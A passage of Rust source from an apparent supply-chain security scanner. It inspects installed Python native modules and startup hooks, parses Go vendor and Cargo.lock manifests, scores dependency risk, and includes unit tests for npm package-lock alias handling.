            // NativeUninspectable coverage signal, so it is surfaced rather than ignored.
            let Ok(meta) = std::fs::symlink_metadata(&entry) else {
                continue;
            };
            if meta.file_type().is_dir() && depth < MAX_NATIVE_WALK_DEPTH {
                stack.push((entry, depth + 1));
            } else if !meta.file_type().is_dir() && is_native_module_path(&entry) {
                native_paths.push(entry);
            }
        }
    }
    native_paths.sort();

    for path in native_paths {
        // Read the whole module (no-follow, capped). A module OVER the native-parse
        // cap, a symlinked/non-regular final component, or an I/O error leaves the
        // module UNINSPECTED. Do not skip silently and do not fabricate an execution
        // entry: record an HONEST Low-confidence "uninspectable native module" signal
        // (a partial-coverage marker, not a danger leg) so the gap is visible. The
        // installed walk does not stream above-cap members (the archive reader owns
        // that path), so the size-cap case is a real coverage gap here. A vanished
        // file (a race with the walk) is a benign gap and stays silent. This signal
        // path does NOT increment `native_modules_triaged`: the module was not
        // triaged, and counting it would overstate coverage.
        let bytes = match crate::util::read_text_no_follow_capped(&path, MAX_NATIVE_MODULE_BYTES) {
            Ok(bytes) => bytes,
            Err(OpenRegularError::NotFound) => continue,
            Err(err) => {
                let reason = match err {
                    OpenRegularError::TooLarge => "the module exceeds the native-parse size cap",
                    OpenRegularError::NotRegularFile => {
                        "a symlinked or non-regular final component (read refused, not followed)"
                    }
                    OpenRegularError::Io(_) => "a permission or I/O error",
                    OpenRegularError::NotFound => unreachable!("NotFound handled above"),
                };
                report.native_signals.push(ArtifactSignal {
                    kind: ArtifactSignalKind::NativeUninspectable,
                    location: SubjectLocation::installed(path.clone()),
                    evidence: format!(
                        "native module could not be triaged ({reason}); its content is unknown, \
                         not known-clean"
                    ),
                    confidence: EdgeConfidence::Low,
                });
                continue;
            }
        };
        let sha256 = {
            use sha2::{Digest, Sha256};
            hex::encode(Sha256::digest(&bytes))
        };
        let location = SubjectLocation::installed(path.clone());
        let handoff = NativeMemberHandoff::Buffered {
            location: location.clone(),
            bytes,
            sha256,
        };

        report.native_modules_triaged += 1;

        // An unowned native module (owned by no distribution's RECORD) is a strong
        // corroborator on its own (the plan lists an unowned native executable as a
        // High/Critical corroborator). Resolve ownership by the module's path
        // relative to site-packages.
        let unowned = path
            .strip_prefix(site)
            .ok()
            .and_then(|rel| rel.to_str())
            .map(|rel| !index.is_owned(&NormalizedInstalledPath::new(rel)))
            .unwrap_or(false);

        // `unowned` (module path in NO RECORD) is a distinct corroborator, NOT a hash
        // match, so it is passed as the dedicated `unowned` arg (known_malicious = false).
        let triage = triage_native(&handoff, false, unowned);
        report.native_signals.extend(triage.signals);
        report.native_execution_edges.extend(triage.edges);
        if let Some(finding) = triage.finding {
            report.native_findings.push(finding);
        }
    }
}

/// Whether a path names a native module by extension (`.so`/`.dylib`/`.pyd`/
/// `.node`), including a versioned ELF shared object (`libfoo.so.3`,
/// `libbar.so.1.2.3`). Mirrors the archive reader's `NativeModule` classification.
fn is_native_module_path(path: &Path) -> bool {
    let Some(name) = path.file_name().and_then(|n| n.to_str()) else {
        return false;
    };
    let lower = name.to_ascii_lowercase();
    lower.ends_with(".dylib")
        || lower.ends_with(".pyd")
        || lower.ends_with(".node")
        || is_versioned_so(&lower)
}

/// Whether `name` (already lowercased) matches `*.so` with an optional trailing
/// numeric version chain, i.e. `\.so(\.\d+)*$`: `foo.so`, `libcrypto.so.3`,
/// `libfoo.so.1.2.3`. Anchored at the END: trailing `.<digits>` segments are
/// stripped first, then the remainder must end in `.so`, so `foo.sober` and a
/// non-numeric suffix like `foo.so.dev` do not match.
fn is_versioned_so(name: &str) -> bool {
    // Strip trailing `.<digits>` version segments (`.3`, `.1.2.3`).
    let mut base = name;
    while let Some((head, last)) = base.rsplit_once('.') {
        if last.is_empty() || !last.bytes().all(|b| b.is_ascii_digit()) {
            break;
        }
        base = head;
    }
    base.ends_with(".so")
}

/// Discover every `<name>-<version>.dist-info` directory in a `site-packages`
/// root, returning each with its `DistributionIdentity` (read from METADATA).
fn discover_dist_infos(site: &Path) -> Vec<(PathBuf, crate::artifact::DistributionIdentity)> {
    use crate::artifact::DistributionIdentity;
    use crate::location::SubjectLocation;

    let mut out: Vec<(PathBuf, DistributionIdentity)> = Vec::new();
    let Ok(rd) = std::fs::read_dir(site) else {
        return out;
    };
    let mut dist_infos: Vec<PathBuf> = rd
        .filter_map(Result::ok)
        // Use the DirEntry's file type (NO symlink follow): a planted
        // `foo.dist-info -> /outside` symlink must not be accepted as a dist-info directory
        // and route later METADATA/RECORD reads through the symlink (the no-follow read
        // helpers protect only the FINAL component). The directory must be a REAL directory.
        .filter(|e| {
            // Case-INsensitive `.dist-info` match: on a case-insensitive filesystem a tampered
            // distribution installed as `Evil-1.0.DIST-INFO` still imports, but a case-sensitive
            // suffix check would skip it entirely - so its RECORD integrity is never verified and
            // its duplicate-owned paths / unowned startup hooks are never detected.
            e.file_type().map(|ft| ft.is_dir()).unwrap_or(false)
                && e.file_name()
                    .to_str()
                    .is_some_and(|n| n.to_ascii_lowercase().ends_with(".dist-info"))
        })
        .map(|e| e.path())
        .collect();
    dist_infos.sort();
    for dist_info in dist_infos {
        let metadata = dist_info.join("METADATA");
        let (name, version) = match read_dist_info_metadata(&metadata) {
            Some(nv) => nv,
            // Fall back to the directory name when METADATA is unreadable, so the
            // distribution still participates in ownership/duplicate detection.
            None => match dist_info_dir_identity(&dist_info) {
                Some(nv) => nv,
                None => continue,
            },
        };
        out.push((
            dist_info.clone(),
            DistributionIdentity {
                ecosystem: Ecosystem::PyPI,
                name,
                version,
                dist_info_path: SubjectLocation::installed(dist_info),
            },
        ));
    }
    out
}

/// Parse `<name>-<version>.dist-info` -> `(name, Some(version))` from the
/// directory name, a fallback identity when METADATA is unreadable.
fn dist_info_dir_identity(dist_info: &Path) -> Option<(String, Option<String>)> {
    let dir = dist_info.file_name()?.to_str()?;
    let stem = dir.strip_suffix(".dist-info")?;
    let idx = stem.rfind('-')?;
    let (name, version) = stem.split_at(idx);
    let version = &version[1..];
    if name.is_empty() || version.is_empty() {
        return None;
    }
    Some((name.to_string(), Some(version.to_string())))
}

/// The maximum startup-hook body size read for execution analysis. A `.pth` /
/// `.start` / `sitecustomize.py` is tiny in practice (bytes to a few KiB); cap at
/// 1 MiB so a pathological file cannot drive an unbounded read. A body over the
/// cap is left in the inventory but not body-analyzed.
const MAX_STARTUP_HOOK_BYTES: u64 = 1024 * 1024;

/// Scan a `site-packages` root (top level only) for startup-execution files. An
/// unowned `sitecustomize.py`/`usercustomize.py` emits a `SitecustomizeUnowned`
/// signal AND is recorded in `unowned_startup_hooks`; `.pth`/`.start`/`.egg-link`
/// are recorded in `startup_inventory`. B6: the `.pth`/`.start` and
/// `sitecustomize.py`/`usercustomize.py` BODIES are then read (no-follow, capped)
/// and analyzed for execution content via [`crate::artifact::pth::analyze_body`],
/// folding the granular startup signals / execution edges / cross-runtime flag
/// into `report` for the two startup-hook correlations.
fn scan_site_root_startup(
    site: &Path,
    index: &crate::artifact::record::OwnershipIndex,
    report: &mut InstalledIntegrityReport,
) {
    use crate::artifact::record::NormalizedInstalledPath;
    use crate::artifact::{ArtifactSignal, ArtifactSignalKind, EdgeConfidence};
    use crate::location::SubjectLocation;

    let Ok(rd) = std::fs::read_dir(site) else {
        return;
    };
    let mut names: Vec<(String, PathBuf)> = rd
        .filter_map(Result::ok)
        .filter_map(|e| {
            let p = e.path();
            let n = p.file_name()?.to_str()?.to_string();
            Some((n, p))
        })
        .collect();
    names.sort();

    for (name, path) in names {
        let lower = name.to_ascii_lowercase();
        if lower == "sitecustomize.py" || lower == "usercustomize.py" {
            // Owned by a distribution? Probe ownership under BOTH the site-relative
            // filename and the file's absolute path: a conda/system RECORD may list
            // sitecustomize.py with an absolute path, so a bare-filename probe alone
            // would miss it and raise a false SitecustomizeUnowned (Block) on a hook
            // that is legitimately owned.
            let key = NormalizedInstalledPath::new(&name);
            let abs_key = NormalizedInstalledPath::new(&path.to_string_lossy());
            if !index.is_owned(&key) && !index.is_owned(&abs_key) {
                report
                    .unowned_startup_hooks
                    .push(path.display().to_string());
                report.signals.push(ArtifactSignal {
                    kind: ArtifactSignalKind::SitecustomizeUnowned,
                    location: SubjectLocation::installed(path.clone()),
                    evidence: format!(
                        "{name} present at the site-packages root but owned by no installed \
                         distribution (executes at interpreter start)"
                    ),
                    confidence: EdgeConfidence::High,
                });
            }
            // B6: analyze the sitecustomize/usercustomize MODULE body for execution
            // content regardless of ownership (an OWNED but hostile hook still
            // executes; ownership is a B5 corroborator, not an exemption here).
            analyze_startup_hook_body(
                &path,
                crate::artifact::pth::StartupHookKind::SiteCustomize,
                report,
            );
        } else if lower.ends_with(".pth") || lower.ends_with(".start") {
            // Inventory + B6 body analysis (the executing-content surface).
            report.startup_inventory.push(path.display().to_string());
            let kind = if lower.ends_with(".start") {
                crate::artifact::pth::StartupHookKind::Start
            } else {
                crate::artifact::pth::StartupHookKind::Pth
            };
            analyze_startup_hook_body(&path, kind, report);
        } else if lower.ends_with(".egg-link") {
            // `.egg-link` points at a project dir (one path per line); it is an
            // editable-install pointer, not executable startup code. Inventory only.
            report.startup_inventory.push(path.display().to_string());
        }
    }
}

/// Read one startup-hook body (no-follow, capped) and fold its B6 execution
/// analysis into `report`: the granular startup signals, the execution edges
/// (including a cross-runtime edge when a foreign runtime is launched), and the
/// cross-runtime flag. A body that is unreadable or over [`MAX_STARTUP_HOOK_BYTES`]
/// contributes nothing (best-effort; the inventory still records the file).
fn analyze_startup_hook_body(
    path: &Path,
    kind: crate::artifact::pth::StartupHookKind,
    report: &mut InstalledIntegrityReport,
) {
    use crate::artifact::{
        ArtifactSignal, ArtifactSignalKind, EdgeConfidence, ExecutionEdge, ExecutionTrigger,
    };
    use crate::location::SubjectLocation;
    use crate::util::OpenRegularError;

    let bytes = match crate::util::read_text_no_follow_capped(path, MAX_STARTUP_HOOK_BYTES) {
        Ok(bytes) => bytes,
        // A vanished file (a race between the directory walk and the read) is a
        // benign coverage gap with no hook left to inspect: stay silent.
        Err(OpenRegularError::NotFound) => return,
        // A read that was REFUSED (a symlinked / non-regular final component that
        // O_NOFOLLOW would not open, a body over the size cap, or a permission /
        // I/O error) leaves an inventoried startup hook UNINSPECTED. Do not treat
        // it as clean: record a Low-confidence "uninspectable startup hook" signal
        // so the coverage gap is visible. This does not on its own promote to a
        // Block (it is not a danger leg in `startup_correlated_findings`), but a
        // planted symlink or a deliberately unreadable hook is no longer silent.
        Err(err) => {
            let reason = match err {
                OpenRegularError::NotRegularFile => {
                    "a symlinked or non-regular final component (read refused, not followed)"
                }
                OpenRegularError::TooLarge => "the body exceeds the inspection size cap",
                OpenRegularError::Io(_) => "a permission or I/O error",
                OpenRegularError::NotFound => unreachable!("NotFound handled above"),
            };
            report.startup_signals.push(ArtifactSignal {
                kind: ArtifactSignalKind::StartupHookUninspectable,
                location: SubjectLocation::installed(path.to_path_buf()),
                evidence: format!(
                    "{} startup hook could not be inspected ({reason}); its content is unknown, \
                     not known-clean",
                    kind.label()
                ),
                confidence: EdgeConfidence::Low,
            });
            return;
        }
    };
    // A startup hook is text; decode lossily so a stray non-UTF-8 byte does not
    // drop the whole body (the analyzer is substring-based and tolerates it).
    let body = String::from_utf8_lossy(&bytes);
    let loc = SubjectLocation::installed(path.to_path_buf());
    let analysis = crate::artifact::pth::analyze_body(&body, &loc, kind);

    report.startup_signals.extend(analysis.signals);

    // A plain bootstrap import emits an execution edge (startup hook imports a
    // module, which runs its top-level code). The owning distribution is not
    // resolved here (that is B5's ownership index / B8's cross-artifact pass); the
    // edge records the hook -> module relationship with the module text.
    if analysis.capabilities.cross_runtime {
        report.startup_cross_runtime = true;
        report.startup_execution_edges.push(ExecutionEdge {
            from: loc.clone(),
            trigger: ExecutionTrigger::CrossRuntimeInvocation,
            to: SubjectLocation::default(),
            mechanism: "startup hook launches a foreign language runtime (Bun/Node/Deno)"
                .to_string(),
            confidence: crate::artifact::EdgeConfidence::High,
        });
    }
    // Emit a generic import edge for each executing bootstrap line (the
    // "startup hook imports module" relationship the plan calls for), so the JSON
    // report carries the edge even when no cross-runtime launch is present.
    for line in &analysis.lines {
        if line.class.executes() {
            report.startup_execution_edges.push(ExecutionEdge {
                from: loc.clone(),
                trigger: kind.trigger(),
                to: SubjectLocation::default(),
                mechanism: format!("startup line imports/executes: {}", line.text.trim()),
                confidence: crate::artifact::EdgeConfidence::Medium,
            });
        }
    }
}

/// Walk `vendor/` for vendored Go modules (`host/owner/repo`-shaped names).
fn walk_vendor_go(
    root: &Path,
    cap: usize,
    declared: &mut Vec<(DeclaredDependency, String)>,
    manifest_labels: &mut Vec<String>,
    truncated_at: &mut Option<usize>,
    label_for: &dyn Fn(&Path) -> String,
) {
    // Prefer the authoritative `modules.txt` when present; otherwise treat any
    // dir three deep under `vendor/` as a candidate module.
    let modules_txt = root.join("modules.txt");
    if modules_txt.is_file() {
        let text = std::fs::read_to_string(&modules_txt).unwrap_or_default();
        let label = label_for(&modules_txt);
        manifest_labels.push(label.clone());
        for line in text.lines() {
            let trimmed = line.trim();
            // `# host/owner/mod v1.2.3` is a module header line.
            let Some(rest) = trimmed.strip_prefix("# ") else {
                continue;
            };
            let mut parts = rest.split_whitespace();
            let Some(module) = parts.next() else { continue };
            if module.is_empty() || !is_plausible_package_name(module) {
                continue;
            }
            let version = parts.next().map(str::to_string);
            if declared.len() >= cap {
                *truncated_at = Some(cap);
                return;
            }
            declared.push((
                DeclaredDependency {
                    name: module.to_string(),
                    alias: None,
                    ecosystem: Ecosystem::Go,
                    // `modules.txt` records the concrete resolved module version.
                    version: lock_version_intent(version),
                    dev: false,
                },
                label.clone(),
            ));
        }
        return;
    }
    // Fallback: walk depth-3 directories under `vendor/`.
    let mut seen: BTreeSet<String> = BTreeSet::new();
    for host in read_sorted_dirs(root) {
        if truncated_at.is_some() {
            return;
        }
        for owner in read_sorted_dirs(&host) {
            if truncated_at.is_some() {
                return;
            }
            for mod_dir in read_sorted_dirs(&owner) {
                if declared.len() >= cap {
                    *truncated_at = Some(cap);
                    return;
                }
                let rel = match mod_dir.strip_prefix(root) {
                    Ok(p) => p.display().to_string(),
                    Err(_) => continue,
                };
                if !seen.insert(rel.clone()) {
                    continue;
                }
                let label = label_for(&mod_dir);
                manifest_labels.push(label.clone());
                declared.push((
                    DeclaredDependency {
                        name: rel,
                        alias: None,
                        ecosystem: Ecosystem::Go,
                        // Vendored layout carries no version on disk.
                        version: VersionIntent::Unspecified,
                        dev: false,
                    },
                    label,
                ));
            }
        }
    }
}

/// Sorted list of immediate subdirectories of `p`.
fn read_sorted_dirs(p: &Path) -> Vec<PathBuf> {
    let mut out: Vec<PathBuf> = std::fs::read_dir(p)
        .map(|rd| {
            rd.filter_map(Result::ok)
                .map(|e| e.path())
                .filter(|x| x.is_dir())
                .collect()
        })
        .unwrap_or_default();
    out.sort();
    out
}

/// Parse a `Cargo.lock` into one [`DeclaredDependency`] per `[[package]]`.
fn parse_cargo_lock(text: &str) -> Vec<DeclaredDependency> {
    let Ok(doc) = toml::from_str::<toml::Value>(text) else {
        return Vec::new();
    };
    let mut out: Vec<DeclaredDependency> = Vec::new();
    let mut seen: BTreeSet<(String, Option<String>)> = BTreeSet::new();
    let Some(packages) = doc.get("package").and_then(|p| p.as_array()) else {
        return out;
    };
    for pkg in packages {
        let Some(name) = pkg.get("name").and_then(|v| v.as_str()) else {
            continue;
        };
        if !is_plausible_package_name(name) {
            continue;
        }
        let version = pkg
            .get("version")
            .and_then(|v| v.as_str())
            .map(str::to_string)
            .filter(|s| !s.is_empty());
        if seen.insert((name.to_string(), version.clone())) {
            out.push(DeclaredDependency {
                name: name.to_string(),
                alias: None,
                ecosystem: Ecosystem::Crates,
                // Cargo.lock pins a concrete resolved version.
                version: lock_version_intent(version),
                dev: false,
            });
        }
    }
    out
}

/// Registry answers by package and exact version.
pub(crate) type ApiCache =
    std::collections::HashMap<(Ecosystem, String, Option<String>), ApiSignals>;

/// Score one declared dependency into a [`DependencyAssessment`].
pub(crate) fn assess_dependency(
    dep: &DeclaredDependency,
    manifest: &str,
    request: &ScanRequest,
    api_cache: &mut ApiCache,
) -> DependencyAssessment {
    let name_vs_popular = package_risk::classify_name(request.db, dep.ecosystem, &dep.name);
    let malicious_typosquat_of = request
        .db
        .and_then(|db| db.check_typosquat(dep.ecosystem, &dep.name))
        .map(|ts| ts.target_name);

    // Registry-API signals — only on an `--online` scan, memoized per package.
    let api = match &request.online {
        OnlineMode::Off => ApiSignals::offline(),
        OnlineMode::Resolver(resolve) => {
            let version = dep.version.exact_version();
            let key = (dep.ecosystem, dep.name.clone(), version.map(str::to_string));
            api_cache
                .entry(key)
                .or_insert_with(|| resolve(dep.ecosystem, &dep.name, version))
                .clone()
        }
    };

    let signals = PackageSignals {
        ecosystem: dep.ecosystem,
        name: dep.name.clone(),
        // Manifest-declared version, carried through to OSV correlation.
        version: dep.version.as_version_str().map(str::to_string),
        threat_db_missing: request.db.is_none(),
        name_vs_popular: name_vs_popular.clone(),
        malicious_typosquat_of,
        // A manifest scan never has package content on disk, so content signals
        // are always NotInspected (use `package risk --path` to inspect content).
        content_signals: ContentSignals::NotInspected,
        api,
    };
    let risk = package_risk::score_package(&signals);

    let slopsquat = slopsquat(&dep.name, &name_vs_popular, request.db, dep.ecosystem);

    // Constraint-aware threat-DB assessment (A1e). A clean `NoRecord` is dropped
    // so reports gain no noise; only an actual signal is stored. No-DB stays
    // fail-open (no assessment).
    let threat_assessment =
        request.db.and_then(
            |db| match db.assess_package(dep.ecosystem, &dep.name, &dep.version) {
                PackageThreatAssessment::NoRecord => None,
                other => Some(other),
            },
        );

    let allowlisted = (request.is_allowlisted)(dep.ecosystem, &dep.name);

    DependencyAssessment {
        dependency: dep.clone(),
        manifest: manifest.to_string(),
        risk,
        slopsquat,
        threat_assessment,
        allowlisted,
    }
}

/// A scan-root-relative label for a manifest path, falling back to the full
/// path when it is not under the root.
fn relative_label(root: &Path, manifest: &Path) -> String {
    // When the root is a file, the manifest *is* the root.
    if root.is_file() {
        return manifest.display().to_string();
    }
    manifest
        .strip_prefix(root)
        .map(|rel| rel.display().to_string())
        .unwrap_or_else(|_| manifest.display().to_string())
}

impl EcosystemScanReport {
    /// The action the verdict resolved to.
    pub fn action(&self) -> Action {
        self.verdict.action
    }

    /// Count of dependencies whose findings were suppressed by an allowlist.
    pub fn allowlisted_count(&self) -> usize {
        self.assessments.iter().filter(|a| a.allowlisted).count()
    }

    /// The highest risk score across all assessed dependencies (0 when none).
    pub fn max_risk_score(&self) -> u32 {
        self.assessments
            .iter()
            .map(|a| a.risk.score)
            .max()
            .unwrap_or(0)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    // repo-0380: rule-scoped allowlist entries suppress only their own rule.
    #[test]
    fn rule_scoped_allowlist_suppresses_only_the_named_rule() {
        let mut policy = crate::policy::Policy::default();
        policy.allowlist_rules.push(crate::policy::AllowlistRule {
            rule_id: "threat_package_typosquat".to_string(),
            patterns: vec!["left-pad".to_string()],
        });
        assert!(rule_scoped_allowlisted(
            &policy,
            Ecosystem::Npm,
            "left-pad",
            "threat_package_typosquat"
        ));
        assert!(!rule_scoped_allowlisted(
            &policy,
            Ecosystem::Npm,
            "left-pad",
            "threat_malicious_package"
        ));
        assert!(!rule_scoped_allowlisted(
            &policy,
            Ecosystem::Npm,
            "other-pkg",
            "threat_package_typosquat"
        ));
        policy.allowlist_rules[0].patterns = vec![" NPM:Left-Pad ".into()];
        assert!(rule_scoped_allowlisted(
            &policy,
            Ecosystem::Npm,
            "left-pad",
            "THREAT_PACKAGE_TYPOSQUAT"
        ));
        assert!(!rule_scoped_allowlisted(
            &policy,
            Ecosystem::Npm,
            "left_pad",
            "threat_package_typosquat"
        ));
        assert!(!rule_scoped_allowlisted(
            &policy,
            Ecosystem::PyPI,
            "left-pad",
            "threat_package_typosquat"
        ));
    }

    #[test]
    fn manifest_kind_classifies_known_filenames() {
        assert_eq!(
            ManifestKind::from_file_name("package.json"),
            Some(ManifestKind::NpmPackageJson)
        );
        assert_eq!(
            ManifestKind::from_file_name("Cargo.toml"),
            Some(ManifestKind::CargoToml)
        );
        assert_eq!(
            ManifestKind::from_file_name("requirements-dev.txt"),
            Some(ManifestKind::PyRequirementsTxt)
        );
        assert_eq!(ManifestKind::from_file_name("README.md"), None);
        assert_eq!(ManifestKind::from_file_name("config.toml"), None);
    }

    #[test]
    fn manifest_kind_maps_to_ecosystem() {
        assert_eq!(ManifestKind::CargoToml.ecosystem(), Ecosystem::Crates);
        assert_eq!(ManifestKind::GoMod.ecosystem(), Ecosystem::Go);
        assert_eq!(ManifestKind::PyPyprojectToml.ecosystem(), Ecosystem::PyPI);
    }

    #[test]
    fn parse_package_json_extracts_deps_and_dev_deps() {
        let text = r#"{
            "name": "app",
            "dependencies": { "react": "^18.0.0", "lodash": "4.17.21" },
            "devDependencies": { "jest": "^29.0.0" }
        }"#;
        let deps = parse_package_json(text).expect("valid JSON parses");
        assert_eq!(deps.len(), 3);
        let react = deps.iter().find(|d| d.name == "react").unwrap();
        assert!(!react.dev);
        // A semver range is preserved as an unresolved Constraint (its text is
        // still reported as the version string).
        assert_eq!(react.version.as_version_str(), Some("^18.0.0"));
        assert!(matches!(
            react.version,
            VersionIntent::Constraint { parsed: None, .. }
        ));
        // A plain version is an exact pin.
        let lodash = deps.iter().find(|d| d.name == "lodash").unwrap();
        assert_eq!(lodash.version, VersionIntent::Exact("4.17.21".to_string()));
        let jest = deps.iter().find(|d| d.name == "jest").unwrap();
        assert!(jest.dev, "devDependencies must be tagged dev");
    }

    #[test]
    fn parse_package_json_npm_alias_uses_target_identity() {
        let text = r#"{
          "dependencies": {
            "safe": "npm:knownbad@1.2.3",
            "@friendly/safe": "npm:@hostile/knownbad@2.3.4"
          }
        }"#;
        let deps = parse_package_json(text).expect("valid package.json");
        assert_eq!(deps.len(), 2);
        assert!(deps.iter().any(|dep| {
            dep.name == "knownbad"
                && dep.alias.as_deref() == Some("safe")
                && dep.version == VersionIntent::Exact("1.2.3".to_string())
        }));
        assert!(deps.iter().any(|dep| {
            dep.name == "@hostile/knownbad"
                && dep.alias.as_deref() == Some("@friendly/safe")
                && dep.version == VersionIntent::Exact("2.3.4".to_string())
        }));
    }

    #[test]
    fn parse_package_json_handles_malformed() {
        // Malformed JSON → `None` (the manifest could not be parsed).
        assert!(parse_package_json("{not json").is_none());
        assert!(parse_package_json("").is_none());
        // Valid JSON with no dependency fields → `Some(empty)`: it parsed, it
        // just declares nothing.
        assert_eq!(parse_package_json(r#"{"name":"x"}"#), Some(Vec::new()));
    }

    #[test]
    fn parse_package_lock_v3_reads_packages_map() {
        let text = r#"{
            "lockfileVersion": 3,
            "packages": {
                "": { "name": "root" },
                "node_modules/lodash": { "version": "4.17.21" },
                "node_modules/jest": { "version": "29.0.0", "dev": true },
                "node_modules/a/node_modules/@scope/b": { "version": "1.0.0" }
            }
        }"#;
        let deps = parse_package_lock(text).expect("valid lockfile JSON parses");
        assert!(deps.iter().any(|d| d.name == "lodash"));
        assert!(deps.iter().any(|d| d.name == "jest" && d.dev));
        // The deepest path key resolves to the scoped name after the last
        // `node_modules/`.
        assert!(
            deps.iter().any(|d| d.name == "@scope/b"),
            "nested scoped package must be extracted: {deps:?}"
        );
        // The root entry ("") must NOT appear.
        assert!(!deps.iter().any(|d| d.name.is_empty()));
    }

    #[test]
    fn parse_package_lock_v1_reads_dependencies_tree() {
        let text = r#"{
            "lockfileVersion": 1,
            "dependencies": {
                "express": {
                    "version": "4.18.2",
                    "dependencies": { "accepts": { "version": "1.3.8" } }
                }
            }
        }"#;
        let deps = parse_package_lock(text).expect("valid lockfile JSON parses");
        assert!(deps.iter().any(|d| d.name == "express"));
        assert!(
            deps.iter().any(|d| d.name == "accepts"),
            "nested v1 deps must be collected"
        );
    }

    #[test]
    fn parse_package_lock_aliases_use_target_identity() {
        let v3 = r#"{
            "lockfileVersion": 3,
            "packages": {
                "": {
                    "name": "root",
                    "dependencies": { "safe": "npm:knownbad@1.2.3" }
                },
                "node_modules/safe": {
                    "name": "knownbad",
                    "version": "1.2.3"
                }
            }
        }"#;
        let deps = parse_package_lock(v3).expect("valid v3 lockfile JSON parses");
        assert_eq!(deps.len(), 1);
        assert_eq!(deps[0].name, "knownbad");
        assert_eq!(deps[0].alias.as_deref(), Some("safe"));
        assert_eq!(deps[0].version, VersionIntent::Resolved("1.2.3".into()));

        let v1 = r#"{
            "lockfileVersion": 1,
            "dependencies": {
                "safe": { "version": "npm:knownbad@1.2.3" }
            }
        }"#;
        let deps = parse_package_lock(v1).expect("valid v1 lockfile JSON parses");
        assert_eq!(deps.len(), 1);
        assert_eq!(deps[0].name, "knownbad");
        assert_eq!(deps[0].alias.as_deref(), Some("safe"));
        assert_eq!(deps[0].version, VersionIntent::Resolved("1.2.3".into()));
    }

    #[test]
    fn npm10_package_lock_alias_without_leaf_name_uses_dependency_target() {
        // npm 10 generated this shape for
        // `"safe": "npm:lodash@4.17.21"`; the optional leaf `name` field was
        // then removed. `npm ci` accepts the lock, so target recovery must use
        // the root dependency declaration rather than that optional field.
        let lock = r#"{
          "name": "alias-fixture",
          "version": "1.0.0",
          "lockfileVersion": 3,
          "requires": true,
          "packages": {
            "": {
              "name": "alias-fixture",
              "version": "1.0.0",
              "dependencies": {
                "safe": "npm:lodash@4.17.21"
              }
            },
            "node_modules/safe": {
              "version": "4.17.21",
              "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.21.tgz"
            }
          }
        }"#;
        let deps = parse_package_lock(lock).expect("npm-ci-compatible alias lock parses");
        assert_eq!(deps.len(), 1);
        assert_eq!(deps[0].name, "lodash");
        assert_eq!(deps[0].alias.as_deref(), Some("safe"));
        assert_eq!(deps[0].version, VersionIntent::Resolved("4.17.21".into()));
    }

    #[test]
    fn package_lock_alias_resolution_handles_nested_and_scoped_names() {
        let lock = r#"{
          "lockfileVersion": 3,
          "packages": {
            "": {
              "dependencies": {
                "@friendly/safe": "npm:@hostile/knownbad@1.2.3",
                "parent": "1.0.0"
              }
            },
            "node_modules/@friendly/safe": { "version": "1.2.3" },
            "node_modules/parent": {
              "version": "1.0.0",
              "dependencies": {
                "@friendly/safe": "npm:@hostile/knownbad@2.3.4"
              }
            },
            "node_modules/parent/node_modules/@friendly/safe": {
              "version": "2.3.4"
            }
          }
        }"#;
        let deps = parse_package_lock(lock).expect("nested scoped aliases parse");
        assert!(deps.iter().any(|dep| {
            dep.name == "@hostile/knownbad"
                && dep.alias.as_deref() == Some("@friendly/safe")
                && dep.version == VersionIntent::Resolved("1.2.3".into())
        }));
        assert!(deps.iter().any(|dep| {
            dep.name == "@hostile/knownbad"
                && dep.alias.as_deref() == Some("@friendly/safe")
                && dep.version == VersionIntent::Resolved("2.3.4".into())
        }));
    }

    #[test]
    fn package_lock_parent_alias_can_resolve_a_hoisted_leaf() {
        // npm hoists a transitive alias when no ancestor needs an incompatible
        // version. The declaring parent is not the installed leaf's path
        // parent, so resolution must walk outward to root node_modules.
        let lock = r#"{
          "lockfileVersion": 3,
          "packages": {
            "": {
              "dependencies": { "fixture-parent": "1.0.0" }
            },
            "node_modules/fixture-parent": {
              "version": "1.0.0",
              "dependencies": { "safe": "npm:lodash@4.17.21" }
            },
            "node_modules/safe": { "version": "4.17.21" }
          }
        }"#;
        let deps = parse_package_lock(lock).expect("hoisted alias lock parses");
        assert!(deps.iter().any(|dep| {
            dep.name == "lodash"
                && dep.alias.as_deref() == Some("safe")
                && dep.version == VersionIntent::Resolved("4.17.21".into())
        }));
    }

    #[test]
    fn package_lock_alias_identity_contradictions_are_rejected() {
        for contradictory_leaf in [
            r#"{ "name": "not-lodash", "version": "4.17.21" }"#,
            r#"{ "name": "lodash", "version": "4.17.20" }"#,
            r#"{ "name": "lodash" }"#,
        ] {
            let lock = format!(
                r#"{{
                  "lockfileVersion": 3,
                  "packages": {{
                    "": {{
                      "dependencies": {{ "safe": "npm:lodash@4.17.21" }}
                    }},
                    "node_modules/safe": {contradictory_leaf}
                  }}
                }}"#
            );
            assert!(
                parse_package_lock(&lock).is_none(),
                "contradictory alias leaf must fail closed: {contradictory_leaf}"
            );
        }

        let missing_required_leaf = r#"{
          "lockfileVersion": 3,
          "packages": {
            "": {
              "dependencies": { "safe": "npm:lodash@4.17.21" }
            }
          }
        }"#;
        assert!(parse_package_lock(missing_required_leaf).is_none());

        let conflicting_hoisted_targets = r#"{
          "lockfileVersion": 3,
          "packages": {
            "": {
              "dependencies": { "parent-a": "1.0.0", "parent-b": "1.0.0" }
            },
            "node_modules/parent-a": {
              "version": "1.0.0",
              "dependencies": { "safe": "npm:lodash@4.17.21" }
            },
            "node_modules/parent-b": {
              "version": "1.0.0",
              "dependencies": { "safe": "npm:underscore@1.13.7" }
            },
            "node_modules/safe": { "version": "4.17.21" }
          }
        }"#;
        assert!(parse_package_lock(conflicting_hoisted_targets).is_none());

        let equals_selector_mismatch = r#"{
          "lockfileVersion": 3,
          "packages": {
            "": {
              "dependencies": { "safe": "npm:lodash@=4.17.21" }
            },
            "node_modules/safe": { "version": "4.17.20" }
          }
        }"#;
        assert!(parse_package_lock(equals_selector_mismatch).is_none());

        let non_concrete_resolved_version = r#"{
          "lockfileVersion": 3,
          "packages": {
            "": {
              "dependencies": { "safe": "npm:lodash@latest" }
            },
            "node_modules/safe": { "version": "latest" }
          }
        }"#;
        assert!(parse_package_lock(non_concrete_resolved_version).is_none());

        let malformed_alias_declaration = r#"{
          "lockfileVersion": 3,
          "packages": {
            "": {
              "dependencies": { "safe": 42 }
            },
            "node_modules/safe": { "version": "4.17.21" }
          }
        }"#;
        assert!(parse_package_lock(malformed_alias_declaration).is_none());
    }

    #[test]
